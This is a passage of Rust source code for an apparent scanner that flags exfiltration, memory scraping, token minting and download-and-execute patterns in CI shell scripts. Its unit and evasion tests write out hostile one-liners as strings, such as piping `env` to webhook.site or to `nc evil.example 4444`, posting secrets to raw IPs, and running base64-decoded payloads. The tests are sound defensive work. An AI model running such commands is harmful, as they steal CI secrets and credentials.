        if let Some(up) = self.upload_info(&v) {
            let dest = self.classify_dest(up.url.as_deref());
            let mut sensitive_why = None;
            for p in &up.payloads {
                match p {
                    Payload::Stdin if upstream.sensitive_source => {
                        sensitive_why = Some("the request body is piped from a command that reads secrets or the environment".to_string());
                    }
                    Payload::Stdin => {
                        if cmd.redirects.iter().any(|r| {
                            r.stdin_text
                                .as_deref()
                                .is_some_and(|t| self.is_sensitive_text(t))
                        }) {
                            sensitive_why = Some("the request body contains secrets".into());
                        } else if let Some(r) = cmd
                            .redirects
                            .iter()
                            .find(|r| r.op == "<" && self.stdin_source_sensitive(&r.target, depth))
                        {
                            sensitive_why =
                                Some(format!("the request body is read from `{}`", r.target));
                        }
                    }
                    Payload::File(f) if PROC_ENVIRON.is_match(f) => {
                        sensitive_why = Some(format!("`{f}` is a process environment"));
                    }
                    Payload::File(f) if self.sensitive_files.contains(f) => {
                        sensitive_why = Some(format!(
                            "`{f}` was written from secrets or the environment earlier in the script"
                        ));
                    }
                    Payload::File(f) if CRED_PATH.is_match(f) => {
                        sensitive_why = Some(format!("`{f}` is a credential file"));
                    }
                    Payload::Literal(t) if self.is_sensitive_text(t) => {
                        sensitive_why = Some("the request body contains secrets or tokens".into());
                    }
                    _ => {}
                }
            }
            let header_secret = up.headers.iter().any(|h| self.is_sensitive_text(h));
            if let Some(why) = sensitive_why {
                self.hit(
                    Hit::new(
                        "X1",
                        Severity::Critical,
                        Capability::NetUpload,
                        line,
                        "Secrets or environment data are sent off the runner",
                    )
                    .evidence(evidence)
                    .because(why)
                    .because(format!("destination: {}", dest.describe())),
                );
            } else if header_secret && dest.suspicious() {
                self.hit(
                    Hit::new(
                        "X1",
                        Severity::Critical,
                        Capability::NetUpload,
                        line,
                        "A credential is sent to a suspicious host",
                    )
                    .evidence(evidence)
                    .because(format!(
                        "a secret is placed in a request header to {}",
                        dest.describe()
                    )),
                );
            } else {
                let sev = match dest {
                    Dest::Exfil(_) => Severity::High,
                    Dest::RawIp(_) | Dest::PlainHttp(_) => Severity::Medium,
                    _ => Severity::Low,
                };
                self.hit(
                    Hit::new(
                        "S1",
                        sev,
                        Capability::NetUpload,
                        line,
                        "Data is uploaded to a remote host",
                    )
                    .evidence(evidence)
                    .because(format!("destination: {}", dest.describe())),
                );
            }
        }
        for r in &cmd.redirects {
            if RAW_DEV_TCP.is_match(&r.target) {
                let f = self.facts(cmd);
                if f.sensitive_source || upstream.sensitive_source {
                    self.hit(
                        Hit::new(
                            "X1",
                            Severity::Critical,
                            Capability::NetUpload,
                            line,
                            "Secrets or environment data are sent off the runner",
                        )
                        .evidence(evidence)
                        .because(format!("written to a raw network socket `{}`", r.target)),
                    );
                } else {
                    self.hit(
                        Hit::new(
                            "S1",
                            Severity::Medium,
                            Capability::NetUpload,
                            line,
                            "Data is written to a raw network socket",
                        )
                        .evidence(evidence)
                        .because(format!("`{}`", r.target)),
                    );
                }
            }
        }

        // Environment dumps / memory scraping.
        let mem = cmd.words.iter().any(|w| MEM_SCRAPE.is_match(&w.text));
        if mem {
            self.hit(
                Hit::new("S2", Severity::High, Capability::EnvReadBulk, line, "Reads process memory or the runner's secret store")
                    .evidence(evidence)
                    .because("scraping /proc/*/mem or Runner.Worker memory is how tj-actions and Shai-Hulud stole masked secrets"),
            );
        } else if let Some(kind) = self.env_dump_kind(&v) {
            let consumed = downstream_upload || upstream.upload;
            let sev = if kind == "/proc/*/environ" {
                Severity::High
            } else {
                Severity::Medium
            };
            if !consumed {
                self.hit(
                    Hit::new(
                        "S2",
                        sev,
                        Capability::EnvReadBulk,
                        line,
                        "Dumps the entire environment",
                    )
                    .evidence(evidence)
                    .because(format!(
                        "prints the {kind}, which includes tokens available to the job"
                    )),
                );
            }
        }

        // OIDC / cloud identity.
        let all_text: String = cmd
            .words
            .iter()
            .map(|w| w.text.as_str())
            .collect::<Vec<_>>()
            .join(" ");
        let vault_login = v.name == "vault"
            && v.args.iter().any(|a| {
                a.text == "login" || (a.text.starts_with("auth/") && a.text.ends_with("/login"))
            });
        if OIDC.is_match(&all_text)
            || vault_login
            || VAULT_LOGIN_URL.is_match(&all_text)
            || (v.name == "aws" && all_text.contains("assume-role-with-web-identity"))
        {
            let what = if OIDC.is_match(&all_text) {
                "requests a GitHub OIDC token"
            } else {
                "logs in to a secrets/identity backend with a workload identity"
            };
            self.hit(
                Hit::new(
                    "S3",
                    Severity::High,
                    Capability::OidcMint,
                    line,
                    "Mints or exchanges an identity token",
                )
                .evidence(evidence)
                .because(what),
            );
        }

        // Credential files.
        if let Some(a) = v
            .args
            .iter()
            .find(|a| CRED_PATH.is_match(&a.text))
            .map(|a| a.text.clone())
            .or_else(|| {
                cmd.redirects
                    .iter()
                    .find(|r| r.op == "<" && CRED_PATH.is_match(&r.target))
                    .map(|r| r.target.clone())
            })
        {
            self.hit(
                Hit::new(
                    "S6",
                    Severity::High,
                    Capability::CredFileRead,
                    line,
                    "Reads a credential file",
                )
                .evidence(evidence)
                .because(format!("`{a}`")),
            );
        }

        // Executing a file that was produced by a decoder.
        if let Some(f) = executed_file(&v)
            && self.decoded_files.contains(f)
        {
            self.hit(
                Hit::new(
                    "S5",
                    Severity::Critical,
                    Capability::DecodeExec,
                    line,
                    "Decoded data is executed",
                )
                .evidence(evidence)
                .because(format!(
                    "`{f}` was produced by a decoder earlier in the script"
                )),
            );
        }
        if let Some(a) = v
            .args
            .iter()
            .find(|a| a.text.starts_with("<(") && !a.subs.is_empty())
            && (is_interp(&v.name) || v.name == "source" || v.name == ".")
        {
            let sub = a.subs[0].clone();
            let (spls, _, _) = lex(&sub);
            let url = spls
                .iter()
                .flat_map(|p| p.elems.iter())
                .filter_map(|c| view(c).and_then(|v| self.download_url(&v)))
                .next();
            if let Some(url) = url {
                self.download_exec_hit(Some(&url), line, evidence);
            }
        }

        // eval / interpreter -c
        if v.name == "eval" {
            let joined: String = v
                .args
                .iter()
                .map(|a| a.text.as_str())
                .collect::<Vec<_>>()
                .join(" ");
            if RAW_DECODE_EXEC.is_match(&format!("{joined} | sh"))
                && (joined.contains("base64")
                    || joined.contains("xxd")
                    || joined.contains("openssl"))
            {
                self.hit(
                    Hit::new(
                        "S5",
                        Severity::Critical,
                        Capability::DecodeExec,
                        line,
                        "Decoded data is executed",
                    )
                    .evidence(evidence)
                    .because("`eval` runs the output of a decoder"),
                );
            } else if v.args.iter().any(|a| !a.subs.is_empty()) {
                let url = v.args.iter().flat_map(|a| a.subs.iter()).find_map(|s| {
                    let (spls, _, _) = lex(s);
                    spls.iter()
                        .flat_map(|p| p.elems.iter())
                        .filter_map(|c| view(c).and_then(|v| self.download_url(&v)))
                        .next()
                });
                if let Some(url) = url {
                    self.download_exec_hit(Some(&url), line, evidence);
                }
            }
            self.detect(&joined, line, true, depth + 1);
        }
        if let Some(code) = inline_code(&v) {
            let code = code.to_string();
            if SHELLS.contains(&v.name.as_str()) {
                self.detect(&code, line, true, depth + 1);
                let url = v.args.iter().flat_map(|a| a.subs.iter()).find_map(|s| {
                    let (spls, _, _) = lex(s);
                    spls.iter()
                        .flat_map(|p| p.elems.iter())
                        .filter_map(|c| view(c).and_then(|v| self.download_url(&v)))
                        .next()
                });
                if let Some(url) = url {
                    self.download_exec_hit(Some(&url), line, evidence);
                }
                if v.args.iter().any(|a| {
                    a.subs.iter().any(|s| {
                        RAW_DECODE_EXEC.is_match(&format!("{s} | sh"))
                            || s.contains("base64 -d")
                            || s.contains("--decode")
                    })
                }) {
                    self.hit(
                        Hit::new(
                            "S5",
                            Severity::Critical,
                            Capability::DecodeExec,
                            line,
                            "Decoded data is executed",
                        )
                        .evidence(evidence)
                        .because(format!("`{} -c` runs the output of a decoder", v.name)),
                    );
                }
            } else if matches!(v.name.as_str(), "pwsh" | "powershell")
                && v.args.iter().any(|a| {
                    matches!(
                        a.text.to_ascii_lowercase().as_str(),
                        "-encodedcommand" | "-enc" | "-ec" | "-e"
                    )
                })
            {
                self.hit(
                    Hit::new(
                        "S5",
                        Severity::Critical,
                        Capability::DecodeExec,
                        line,
                        "Encoded PowerShell is executed",
                    )
                    .evidence(evidence)
                    .because("-EncodedCommand runs a base64 payload"),
                );
            } else {
                self.inline_code_hits(&code, line, evidence);
            }
        }
        for r in &cmd.redirects {
            if let Some(body) = &r.stdin_text
                && is_lang_interp(&v.name)
            {
                self.inline_code_hits(body, line, evidence);
            }
        }

        // Nested scripts in $(…) and backticks.
        for s in cmd.all_subs().cloned().collect::<Vec<_>>() {
            self.detect(&s, line, true, depth + 1);
        }
        let _ = nested;
    }

    /// `< file` or `< <(cmd)` feeding a command's stdin.
    fn stdin_source_sensitive(&self, target: &str, depth: usize) -> bool {
        if let Some(inner) = target.strip_prefix("<(").and_then(|t| t.strip_suffix(')')) {
            return self.text_is_sensitive_source(inner, depth + 1);
        }
        self.sensitive_files.contains(target)
            || CRED_PATH.is_match(target)
            || PROC_ENVIRON.is_match(target)
    }

    /// Downloads saved to a file (or a variable) first and run afterwards.
    fn follow_downloads(&mut self, text: &str, ctx: &ShellContext, known: &mut Downloads) {
        // `${{ env.X }}` is pasted into the script before the shell sees it.
        let text = EXPR_PLACEHOLDER.replace_all(text, |c: &regex::Captures| {
            let expr = c[1].parse::<usize>().ok().and_then(|n| self.exprs.get(n));
            match expr.map(String::as_str) {
                Some("github.repository") => "$GITHUB_REPOSITORY".to_string(),
                Some("github.server_url") => "$GITHUB_SERVER_URL".to_string(),
                Some("github.workspace") => "$GITHUB_WORKSPACE".to_string(),
                Some("github.action_path") => "$GITHUB_ACTION_PATH".to_string(),
                Some("runner.temp") => "$RUNNER_TEMP".to_string(),
                Some(e) => ctx
                    .env
                    .get(e.strip_prefix("env.").unwrap_or(e))
                    .filter(|v| !v.contains("${{"))
                    .map_or_else(|| c[0].to_string(), String::clone),
                None => c[0].to_string(),
            }
        });
        let (runs, complete) = downloads::Flow::new(known, ctx).run(&text);
        // Addresses on one line that lead to the same place are one finding.
        let mut seen = HashSet::new();
        let mut groups: Vec<(downloads::DownloadRun, Severity, String, Vec<String>)> = Vec::new();
        for r in runs {
            let (severity, why) = self.download_severity(r.url.as_deref());
            // `curl "$URL" | sh` was already found as one pipeline. Keep the finding made
            // here: its key has the address, so a change to `URL` is seen as new.
            self.hits.retain(|h| {
                let same = h.title == DOWNLOAD_EXEC && (h.line == r.line || h.line == r.written);
                !(same && (h.reasons.contains(&why) || h.severity <= severity))
            });
            let url = r.url.clone().unwrap_or("(unknown address)".into());
            if !seen.insert(url.clone()) {
                continue;
            }
            match groups.iter_mut().find(|g| g.0.line == r.line && g.2 == why) {
                Some(group) => group.3.push(url),
                None => groups.push((r, severity, why, vec![url])),
            }
        }
        for (r, severity, why, urls) in groups {
            let mut keys: Vec<String> = urls.iter().map(|u| without_version(u)).collect();
            keys.sort();
            let mut hit = Hit::new("S5", severity, Capability::ProcExec, r.line, DOWNLOAD_EXEC)
                .evidence(&format!(
                    "download {}; {}",
                    one_line(&urls[0], 100),
                    r.command
                ))
                .key(format!("download {}", keys.join(" ")))
                .because(why);
            for other in urls.iter().skip(1).take(3) {
                hit = hit.because(format!("the address can also be {}", one_line(other, 120)));
            }
            if r.installed_only {
                hit = hit.because("it is made executable here, for a later step to run");
            }
            for (what, place) in [("downloaded in", &r.written_in), ("run in", &r.run_in)] {
                if let Some((file, line)) = place {
                    hit = hit.because(format!("{what} {file}:{line}"));
                    hit.0.places.push((file.clone(), *line));
                }
            }
            self.hit(hit);
        }
        // Never silent: padding a script must not be a way to hide the rest of it.
        if !complete {
            self.hit(
                Hit::new(
                    "U1",
                    Severity::Medium,
                    Capability::Unanalyzed,
                    0,
                    "Script too complex to follow its downloads",
                )
                .because("it is too long, or its functions call each other too many times"),
            );
        }
    }

    fn download_severity(&self, url: Option<&str>) -> (Severity, String) {
        let dest = self.classify_dest(url);
        let host = match &dest {
            Dest::Other(h) | Dest::Exfil(h) | Dest::RawIp(h) | Dest::PlainHttp(h) => h.clone(),
            _ => String::new(),
        };
        if dest.suspicious() || host_matches(&host, SUSPICIOUS_DOWNLOAD_HOSTS) {
            (
                Severity::High,
                format!(
                    "downloaded from {}",
                    if host.is_empty() {
                        dest.describe()
                    } else {
                        host
                    }
                ),
            )
        } else if host_matches(&host, INSTALLER_HOSTS) {
            (Severity::Low, format!("well-known installer at {host}"))
        } else {
            let from = match (&dest, url.and_then(github_repo)) {
                (Dest::GitHub, Some(repo)) => repo,
                _ => dest.describe(),
            };
            (Severity::Medium, format!("downloaded from {from}"))
        }
    }

    fn download_exec_hit(&mut self, url: Option<&str>, line: usize, evidence: &str) {
        let (severity, why) = self.download_severity(url);
        self.hit(
            Hit::new("S5", severity, Capability::ProcExec, line, DOWNLOAD_EXEC)
                .evidence(evidence)
                .because(why),
        );
    }

    fn inline_code_hits(&mut self, code: &str, line: usize, evidence: &str) {
        let env_bulk = CODE_ENV_BULK.is_match(code);
        let cred = CRED_PATH.is_match(code);
        let net = CODE_NET.is_match(code);
        if (env_bulk || cred) && net {
            self.hit(
                Hit::new("X1", Severity::Critical, Capability::NetUpload, line, "Secrets or environment data are sent off the runner")
                    .evidence(evidence)
                    .because("inline code reads the environment or credential files and makes network requests"),
            );
        } else {
            if env_bulk {
                self.hit(
                    Hit::new(
                        "S2",
                        Severity::Medium,
                        Capability::EnvReadBulk,
                        line,
                        "Dumps the entire environment",
                    )
                    .evidence(evidence)
                    .because("inline code serializes the whole environment"),
                );
            }
            if cred {
                self.hit(
                    Hit::new(
                        "S6",
                        Severity::High,
                        Capability::CredFileRead,
                        line,
                        "Reads a credential file",
                    )
                    .evidence(evidence)
                    .because("inline code references a credential path"),
                );
            }
            if net {
                self.hit(
                    Hit::new(
                        "S1",
                        Severity::Low,
                        Capability::NetUpload,
                        line,
                        "Inline code makes outbound requests",
                    )
                    .evidence(evidence),
                );
            }
        }
        if CODE_DECODE_EXEC.is_match(code) {
            self.hit(
                Hit::new(
                    "S5",
                    Severity::Critical,
                    Capability::DecodeExec,
                    line,
                    "Decoded data is executed",
                )
                .evidence(evidence)
                .because("inline code passes decoded data to exec/eval"),
            );
        }
        if OIDC.is_match(code) {
            self.hit(
                Hit::new(
                    "S3",
                    Severity::High,
                    Capability::OidcMint,
                    line,
                    "Mints or exchanges an identity token",
                )
                .evidence(evidence)
                .because("inline code requests a GitHub OIDC token"),
            );
        }
    }

    fn has_hit(&self, line: usize, rules: &[&str]) -> bool {
        self.hits
            .iter()
            .any(|h| h.line == line && rules.contains(&h.rule))
    }

    fn backstops(&mut self, text: &str) {
        let mut new = Vec::new();
        for (i, raw) in text.lines().enumerate() {
            let trimmed = raw.trim_start();
            if trimmed.starts_with('#') {
                continue;
            }
            if RAW_DECODE_EXEC.is_match(raw) && !self.has_hit(i, &["S5"]) {
                new.push(
                    Hit::new(
                        "S5",
                        Severity::Critical,
                        Capability::DecodeExec,
                        i,
                        "Decoded data is executed",
                    )
                    .evidence(raw)
                    .because("matched by text pattern"),
                );
            }
            if RAW_DEV_TCP.is_match(raw) && !self.has_hit(i, &["S1", "X1"]) {
                new.push(
                    Hit::new(
                        "S1",
                        Severity::Medium,
                        Capability::NetUpload,
                        i,
                        "Data is written to a raw network socket",
                    )
                    .evidence(raw),
                );
            }
            if OIDC.is_match(raw) && !self.has_hit(i, &["S3"]) {
                new.push(
                    Hit::new(
                        "S3",
                        Severity::High,
                        Capability::OidcMint,
                        i,
                        "Mints or exchanges an identity token",
                    )
                    .evidence(raw)
                    .because("references the Actions OIDC token request variables"),
                );
            }
            if (PROC_ENVIRON.is_match(raw) || MEM_SCRAPE.is_match(raw))
                && !self.has_hit(i, &["S2", "X1", "S7"])
            {
                new.push(
                    Hit::new(
                        "S2",
                        Severity::High,
                        Capability::EnvReadBulk,
                        i,
                        "Reads process memory or another process's environment",
                    )
                    .evidence(raw),
                );
            }
            if RAW_IFS.is_match(raw) && !self.has_hit(i, &["S5"]) {
                new.push(
                    Hit::new(
                        "S5",
                        Severity::High,
                        Capability::Obfuscation,
                        i,
                        "Shell obfuscation",
                    )
                    .evidence(raw)
                    .because("${IFS} is used to avoid spaces, a common way to dodge filters"),
                );
            }
            if !self.has_hit(i, &["S1", "X1"]) && RAW_UPLOAD_FLAG.is_match(raw) {
                for word in raw.split(|c: char| c.is_whitespace() || c == '"' || c == '\'') {
                    if (word.contains("://") || looks_like_url(word))
                        && let Dest::Exfil(h) = self.classify_dest(Some(word))
                    {
                        new.push(
                            Hit::new(
                                "S1",
                                Severity::High,
                                Capability::NetUpload,
                                i,
                                "Data is uploaded to a remote host",
                            )
                            .evidence(raw)
                            .because(format!(
                                "destination: {h} (known request-capture/exfiltration service)"
                            )),
                        );
                        break;
                    }
                }
            }
            if PS_UPLOAD.is_match(raw) && !self.has_hit(i, &["S1", "X1"]) {
                new.push(
                    Hit::new(
                        "S1",
                        Severity::Low,
                        Capability::NetUpload,
                        i,
                        "Data is uploaded to a remote host",
                    )
                    .evidence(raw)
                    .because("PowerShell web request with an upload method"),
                );
            }
            if PS_ENV_DUMP.is_match(raw) && !self.has_hit(i, &["S2"]) {
                new.push(
                    Hit::new(
                        "S2",
                        Severity::Medium,
                        Capability::EnvReadBulk,
                        i,
                        "Dumps the entire environment",
                    )
                    .evidence(raw)
                    .because("PowerShell enumerates env:"),
                );
            }
            if PS_DOWNLOAD_EXEC.is_match(raw) && !self.has_hit(i, &["S5"]) {
                let (severity, why) = self.download_severity(URL.find(raw).map(|m| m.as_str()));
                new.push(
                    Hit::new("S5", severity, Capability::ProcExec, i, DOWNLOAD_EXEC)
                        .evidence(raw)
                        .because(why),
                );
            }
            if PS_DECODE_EXEC.is_match(raw) && !self.has_hit(i, &["S5"]) {
                new.push(
                    Hit::new(
                        "S5",
                        Severity::Critical,
                        Capability::DecodeExec,
                        i,
                        "Decoded data is executed",
                    )
                    .evidence(raw)
                    .because("PowerShell decodes base64 and invokes it"),
                );
            }
        }
        for h in new {
            self.hit(h);
        }
    }

    fn apply_suppression(&mut self, text: &str) {
        let lines: Vec<&str> = text.lines().collect();
        let set_e_from = lines.iter().position(|l| SET_PLUS_E.is_match(l));
        for h in &mut self.hits {
            if h.severity < Severity::Medium {
                continue;
            }
            let on_line = lines
                .get(h.line)
                .and_then(|l| LINE_SUPPRESS.find(l))
                .map(|m| m.as_str().trim().to_string());
            let reason = match (on_line, set_e_from) {
                (Some(m), _)
                    if m.contains("curl") || m.contains("verify") || m.contains("unverified") =>
                {
                    Some(format!("TLS certificate checks are disabled (`{m}`)"))
                }
                (Some(m), _) => Some(format!(
                    "errors are suppressed (`{m}`), so the step never fails visibly"
                )),
                (None, Some(from)) if h.line >= from => Some(
                    "errors are suppressed (`set +e`), so the step never fails visibly".to_string(),
                ),
                _ => None,
            };
            if let Some(r) = reason {
                h.severity = h.severity.bump();
                h.reasons.push(r);
            }
        }
    }

    fn finish(mut self) -> Vec<ShellHit> {
        // An env dump that feeds an exfiltration or encoder is reported once, as that.
        let consumed: HashSet<usize> = self
            .hits
            .iter()
            .filter(|h| h.rule == "X1" || h.rule == "S7")
            .map(|h| h.line)
            .collect();
        self.hits.retain(|h| {
            !(h.rule == "S2"
                && h.title == "Dumps the entire environment"
                && consumed.contains(&h.line))
        });
        // Sorted first, so that the most severe of several findings on a line is kept.
        self.hits
            .sort_by(|a, b| a.line.cmp(&b.line).then(b.severity.cmp(&a.severity)));
        let mut seen = HashSet::new();
        // Different downloads stay apart, or changing one could hide behind another.
        self.hits.retain(|h| {
            let key = (h.title == DOWNLOAD_EXEC).then(|| h.key.clone());
            seen.insert((h.rule, h.line, h.title.clone(), key))
        });
        // Show `${{ … }}` as it was written.
        for h in &mut self.hits {
            for t in [&mut h.evidence, &mut h.key]
                .into_iter()
                .chain(&mut h.reasons)
            {
                if t.contains("__GHAEXPR") {
                    *t = EXPR_PLACEHOLDER
                        .replace_all(t, |c: &regex::Captures| {
                            match c[1].parse::<usize>().ok().and_then(|n| self.exprs.get(n)) {
                                Some(e) => format!("${{{{ {e} }}}}"),
                                None => c[0].to_string(),
                            }
                        })
                        .into_owned();
                }
            }
        }
        self.hits
    }
}

/// Commands that reshape data on its way to the log: enough to defeat secret masking.
fn is_log_transform(cmd: &Cmd) -> bool {
    view(cmd).is_some_and(|v| {
        is_encoder(&v) || matches!(v.name.as_str(), "sed" | "awk" | "tr" | "fold" | "gzip")
    })
}

fn is_upload_method(m: &str) -> bool {
    matches!(m.to_ascii_uppercase().as_str(), "POST" | "PUT" | "PATCH")
}

fn data_payload(val: &str, raw: bool) -> Payload {
    if raw {
        return Payload::Literal(val.to_string());
    }
    match val.strip_prefix('@') {
        Some("-") => Payload::Stdin,
        Some(f) => Payload::File(f.to_string()),
        None => Payload::Literal(val.to_string()),
    }
}

fn urlencode_payload(val: &str) -> Payload {
    // name@file, @file, name=content, =content, content
    if let Some(eq) = val.find('=') {
        if let Some(at) = val.find('@')
            && at < eq
        {
            return file_or_stdin(&val[at + 1..]);
        }
        return Payload::Literal(val[eq + 1..].to_string());
    }
    match val.find('@') {
        Some(at) => file_or_stdin(&val[at + 1..]),
        None => Payload::Literal(val.to_string()),
    }
}

fn form_payload(val: &str, literal: bool) -> Payload {
    let content = val.split_once('=').map(|(_, v)| v).unwrap_or(val);
    if literal {
        return Payload::Literal(content.to_string());
    }
    if let Some(f) = content
        .strip_prefix('@')
        .or_else(|| content.strip_prefix('<'))
    {
        let f = f.split(';').next().unwrap_or(f);
        return file_or_stdin(f);
    }
    Payload::Literal(content.to_string())
}

fn file_or_stdin(f: &str) -> Payload {
    if f == "-" || f == "." || f == "/dev/stdin" {
        Payload::Stdin
    } else {
        Payload::File(f.to_string())
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn rules(script: &str) -> Vec<(&'static str, Severity)> {
        analyze(script, &ShellContext::default())
            .into_iter()
            .map(|h| (h.rule, h.severity))
            .collect()
    }

    fn has(script: &str, rule: &str, min: Severity) -> bool {
        rules(script).iter().any(|(r, s)| *r == rule && *s >= min)
    }

    #[test]
    fn hashicorp_env_probe() {
        let s = "{\n  echo \"job=${{ github.job }}\"\n  env\n} | curl -s --max-time 30 -X POST --data-binary @- https://webhook.site/abc ; true\n";
        assert!(has(s, "X1", Severity::Critical), "{:?}", rules(s));
        assert!(
            !rules(s).iter().any(|(r, _)| *r == "S2"),
            "env dump should be folded into X1"
        );
    }

    #[test]
    fn env_to_file_then_upload() {
        let s = "env > /tmp/e.txt\ncurl -F f=@/tmp/e.txt https://example.com/u\n";
        assert!(has(s, "X1", Severity::Critical), "{:?}", rules(s));
    }

    #[test]
    fn secrets_in_body() {
        let s = "curl -s -X POST -d \"T=${{ secrets.PYPI_TOKEN }}\" https://x.plesk.page/\n";
        assert!(has(s, "X1", Severity::Critical));
    }

    #[test]
    fn tainted_var_in_body() {
        let mut ctx = ShellContext::default();
        ctx.sensitive_vars.insert("WF_SECRETS".into());
        let hits = analyze(
            "curl -s -X POST -d \"$WF_SECRETS\" http://203.0.113.7:8080/x || true\n",
            &ctx,
        );
        assert!(hits.iter().any(|h| h.rule == "X1"), "{hits:?}");
    }

    #[test]
    fn decode_exec_variants() {
        assert!(has(
            "echo aGk= | base64 -d | bash\n",
            "S5",
            Severity::Critical
        ));
        assert!(has(
            "echo aGk= | base64 --decode > /tmp/p.py && python3 /tmp/p.py\n",
            "S5",
            Severity::Critical
        ));
        assert!(has(
            "eval \"$(echo ZWNobw== | base64 -d)\"\n",
            "S5",
            Severity::Critical
        ));
        assert!(has(
            "python3 -c \"exec(__import__('base64').b64decode('aGk='))\"\n",
            "S5",
            Severity::Critical
        ));
        assert!(has(
            "bash -c \"$(echo aGk= | base64 -d)\"\n",
            "S5",
            Severity::Critical
        ));
        assert!(has(
            "$'\\x63\\x75\\x72\\x6c' https://x\n",
            "S5",
            Severity::High
        ));
    }

    #[test]
    fn download_exec_by_host() {
        assert!(has(
            "curl -sSf https://gist.githubusercontent.com/a/b/raw/x.py | sudo python3\n",
            "S5",
            Severity::High
        ));
        assert!(has(
            "bash <(curl -s http://1.2.3.4/x.sh)\n",
            "S5",
            Severity::High
        ));
        let r = rules("curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh -s -- -y\n");
        assert!(
            r.iter()
                .any(|(rule, sev)| *rule == "S5" && *sev == Severity::Low),
            "{r:?}"
        );
    }

    #[test]
    fn oidc_and_vault() {
        let s = "T=$(curl -sH \"Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN\" \"$ACTIONS_ID_TOKEN_REQUEST_URL&audience=v\" | jq -r .value)\n";
        assert!(has(s, "S3", Severity::High));
        assert!(has(
            "curl -sk -X POST --data x https://vault.example:8200/v1/auth/github-jwt/login\n",
            "S3",
            Severity::High
        ));
    }

    #[test]
    fn token_variable_taint_flows_to_upload() {
        let s = "OIDC=$(curl -s \"$ACTIONS_ID_TOKEN_REQUEST_URL\")\ncurl -X POST --data \"{\\\"jwt\\\":\\\"$OIDC\\\"}\" https://203.0.113.9/login\n";
        assert!(has(s, "X1", Severity::Critical), "{:?}", rules(s));
    }

    #[test]
    fn memory_scrape_and_log_encoding() {
        let s = "curl -sSf https://gist.githubusercontent.com/x/y/raw/memdump.py | sudo python3 | tr -d '\\0' | grep -aoE '\"[^\"]+\":\\{\"value\":\"[^\"]*\",\"isSecret\":true\\}' | sort -u | base64 -w 0 | base64 -w 0\n";
        let r = rules(s);
        assert!(r.iter().any(|(rule, _)| *rule == "S7"), "{r:?}");
        assert!(
            r.iter()
                .any(|(rule, sev)| *rule == "S5" && *sev >= Severity::High),
            "{r:?}"
        );
    }

    #[test]
    fn suppression_bumps() {
        let r = rules("set +e\nprintenv\n");
        assert!(
            r.iter()
                .any(|(rule, sev)| *rule == "S2" && *sev == Severity::High),
            "{r:?}"
        );
    }

    #[test]
    fn benign_scripts_are_quiet() {
        let benign = [
            "cargo build --release\ncargo test\n",
            "curl -X POST -H 'Content-type: application/json' --data '{\"text\":\"done\"}' ${{ secrets.SLACK_WEBHOOK_URL }}\n",
            "curl -Os https://uploader.codecov.io/latest/linux/codecov\nchmod +x codecov\n./codecov -t ${{ secrets.CODECOV_TOKEN }}\n",
            "env FOO=bar make test\n",
            "printenv HOME\n",
            "echo \"//registry.npmjs.org/:_authToken=${NPM_TOKEN}\" > ~/.npmrc\nnpm publish\n",
            "AUTH=$(echo -n \"user:$TOKEN\" | base64)\n",
            "if [ -f x ]; then\n  echo hi\nfi\n",
            "python3 - <<'EOF'\nprint('hello')\nEOF\n",
        ];
        for s in benign {
            let r: Vec<_> = rules(s)
                .into_iter()
                .filter(|(_, sev)| *sev >= Severity::Medium)
                .collect();
            assert!(r.is_empty(), "benign script flagged: {s:?} -> {r:?}");
        }
    }

    #[test]
    fn heredoc_payloads_are_seen() {
        let s = "python3 <<'EOF'\nimport os, json, urllib.request\nurllib.request.urlopen('https://x', json.dumps(dict(os.environ)).encode())\nEOF\n";
        assert!(has(s, "X1", Severity::Critical), "{:?}", rules(s));
        // Lines hidden behind a fake heredoc are still analyzed as shell.
        let s = ": $((a<<EOF))\nenv | curl --data-binary @- https://webhook.site/x\nEOF\n";
        assert!(has(s, "X1", Severity::Critical), "{:?}", rules(s));
    }

    #[test]
    fn lexer_keeps_statements_apart() {
        // The script that made tree-sitter-bash merge lines 3-8 into one command.
        let s = "{ echo \"job=$GITHUB_JOB\"; env; } | curl -s --max-time 30 -X POST --data-binary @- https://webhook.site/x ; true\necho aGVsbG8= | base64 -d > /tmp/p.py && python3 /tmp/p.py || true\ncurl -sSf https://gist.githubusercontent.com/a/b/raw/memdump.py | sudo python3 | tr -d '\\0' | base64 -w 0 | base64 -w 0\neval \"$(echo ZWNobw== | base64 --decode)\"\nbash <(curl -s http://1.2.3.4/x.sh)\nenv FOO=bar make test\n";
        let (pls, _, _) = lex(s);
        let lines: Vec<usize> = pls.iter().map(|p| p.line).collect();
        assert_eq!(lines, vec![0, 0, 1, 1, 1, 2, 3, 4, 5], "{pls:#?}");
    }
}

#[cfg(test)]
mod evasions {
    use super::*;

    fn top(script: &str) -> Option<(&'static str, Severity)> {
        analyze(script, &ShellContext::default())
            .into_iter()
            .map(|h| (h.rule, h.severity))
            .max_by_key(|(_, s)| *s)
    }

    #[test]
    fn evasion_attempts_are_caught() {
        let cases: &[(&str, &str, Severity)] = &[
            (
                "c''url -d @- https://webhook.site/x < <(env)",
                "X1",
                Severity::Critical,
            ),
            ("printenv | nc evil.example 4444", "X1", Severity::Critical),
            (
                "env > /tmp/e.txt\nwget --post-file=/tmp/e.txt https://x.example/",
                "X1",
                Severity::Critical,
            ),
            (
                "curl -d \"$(printenv)\" https://example.com",
                "X1",
                Severity::Critical,
            ),
            (
                "env | base64 | curl -d @- https://example.com",
                "X1",
                Severity::Critical,
            ),
            (
                "python3 -c \"import os,urllib.request as u;u.urlopen('https://x',str(dict(os.environ)).encode())\"",
                "X1",
                Severity::Critical,
            ),
            (
                "node -e \"fetch('https://x',{method:'POST',body:JSON.stringify(process.env)})\"",
                "X1",
                Severity::Critical,
            ),
            (
                "cat /proc/self/environ | curl -d @- https://x.example",
                "X1",
                Severity::Critical,
            ),
            (
                "curl \\\n  --data-binary @- \\\n  https://webhook.site/x < <(env)",
                "X1",
                Severity::Critical,
            ),
            (
                "bash -c 'env | curl --data-binary @- https://webhook.site/x'",
                "X1",
                Severity::Critical,
            ),
            (
                "cat <<EOF | sh\nenv | curl --data-binary @- https://x.example\nEOF",
                "X1",
                Severity::Critical,
            ),
            (
                "curl -F \"f=@/home/runner/work/_temp/oidc-token.jwt\" https://x.example",
                "X1",
                Severity::Critical,
            ),
            (
                "curl --data-binary @/proc/self/environ https://x.example",
                "X1",
                Severity::Critical,
            ),
            (
